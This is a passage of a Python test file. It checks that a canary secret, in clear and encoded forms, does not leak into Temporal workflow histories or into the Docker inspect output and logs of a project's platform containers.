            plants[f"base64url+{shift}"] = base64.urlsafe_b64encode(before + raw + tail)
            for label in (f"base64+{shift}", f"base64url+{shift}"):
                hunt = Hunt(CANARY)
                hunt.search("planted", label, plants[label])
                assert any(entry.endswith(f": {label}") for entry in hunt.found), (label, tail, hunt.found)
    seen: set[str] = set()
    for label, data in plants.items():
        hunt = Hunt(CANARY)
        hunt.search("planted", label, data)
        assert any(entry.endswith(f": {label}") for entry in hunt.found), (label, hunt.found)
        seen.update(entry.rsplit(": ", 1)[1] for entry in hunt.found)
    assert seen == set(forms_of(CANARY)), seen ^ set(forms_of(CANARY))


@pytest.mark.asyncio
async def test_the_temporal_hunt_follows_child_workflows() -> None:
    """The hunt reads a child workflow a history names, and the child's own children: the canary in a
    grandchild's payload is found. A history that names no child ends the walk."""
    from types import SimpleNamespace

    def history(*children: str, note: str = "") -> str:
        events = [
            {
                "eventType": "EVENT_TYPE_CHILD_WORKFLOW_EXECUTION_STARTED",
                "x": {"workflowExecution": {"workflowId": c, "runId": "r"}},
            }
            for c in children
        ]
        events.append({"note": note})
        return json.dumps({"events": events})

    stored = {"root": history("child"), "child": history("grandchild"), "grandchild": history(note=CANARY)}
    asked: list[str] = []

    class Handle:
        def __init__(self, workflow_id: str) -> None:
            self.workflow_id = workflow_id

        async def fetch_history(self) -> Any:
            asked.append(self.workflow_id)
            return SimpleNamespace(to_json=lambda: stored[self.workflow_id])

    client = SimpleNamespace(get_workflow_handle=lambda workflow_id, run_id=None: Handle(workflow_id))
    histories = await temporal_histories(client, ["root"])
    assert set(histories) == {"root", "child", "grandchild"}, asked
    hunt = Hunt(CANARY)
    for name, text in histories.items():
        hunt.search_decoded("temporal", name, text)
    assert hunt.found == ["temporal: grandchild: clear", "temporal: grandchild: json"], hunt.found


@pytest.mark.skipif(
    not os.environ.get("TRANIBOR_PERSONAL_BUNDLE_PROJECT"),
    reason="needs a running personal bundle (nightly): TRANIBOR_PERSONAL_BUNDLE_PROJECT names its project",
)
def test_the_bundle_holds_no_canary() -> None:
    """Nightly, against the personal bundle after a run on the canary subscription: `docker inspect` and the
    log of every platform container of the compose project hold no form of it. The run itself is the one the
    operator of the job made (the canary in the runner's environment alone, `TRANIBOR_CANARY` naming it)."""
    project = os.environ["TRANIBOR_PERSONAL_BUNDLE_PROJECT"]
    value = os.environ["TRANIBOR_CANARY"]
    containers = subprocess.run(
        ["docker", "ps", "-aq", "--filter", f"label=com.docker.compose.project={project}"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.split()
    assert containers, f"no container in the project {project}"
    hunt = Hunt(value)
    # The positive control: the canary reached the person's own runner (its environment), the one container
    # that is the person's and not the platform's. Without it a clean hunt could be a run that never started.
    runner = subprocess.run(
        [
            "docker",
            "ps",
            "-aq",
            "--filter",
            f"label=com.docker.compose.project={project}",
            "--filter",
            "label=com.docker.compose.service=runner",
        ],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.split()
    assert runner, f"no runner container in the project {project}: the canary reached nobody"
    control = Hunt(value)
    control.search_decoded(
        "docker-inspect",
        runner[0],
        subprocess.run(["docker", "inspect", runner[0]], capture_output=True, check=True).stdout,
    )
    assert any(entry.endswith(": clear") for entry in control.found), (
        "the canary is not in the runner's environment"
    )
    for container in containers:
        if container in runner:  # the person's side, not the platform's
            continue
        inspected = subprocess.run(["docker", "inspect", container], capture_output=True, check=True).stdout
        hunt.search_decoded("docker-inspect", container, inspected)
        logged = subprocess.run(["docker", "logs", container], capture_output=True, check=False)
        hunt.search("docker-logs", container, logged.stdout + logged.stderr)
    assert hunt.found == [], hunt.found
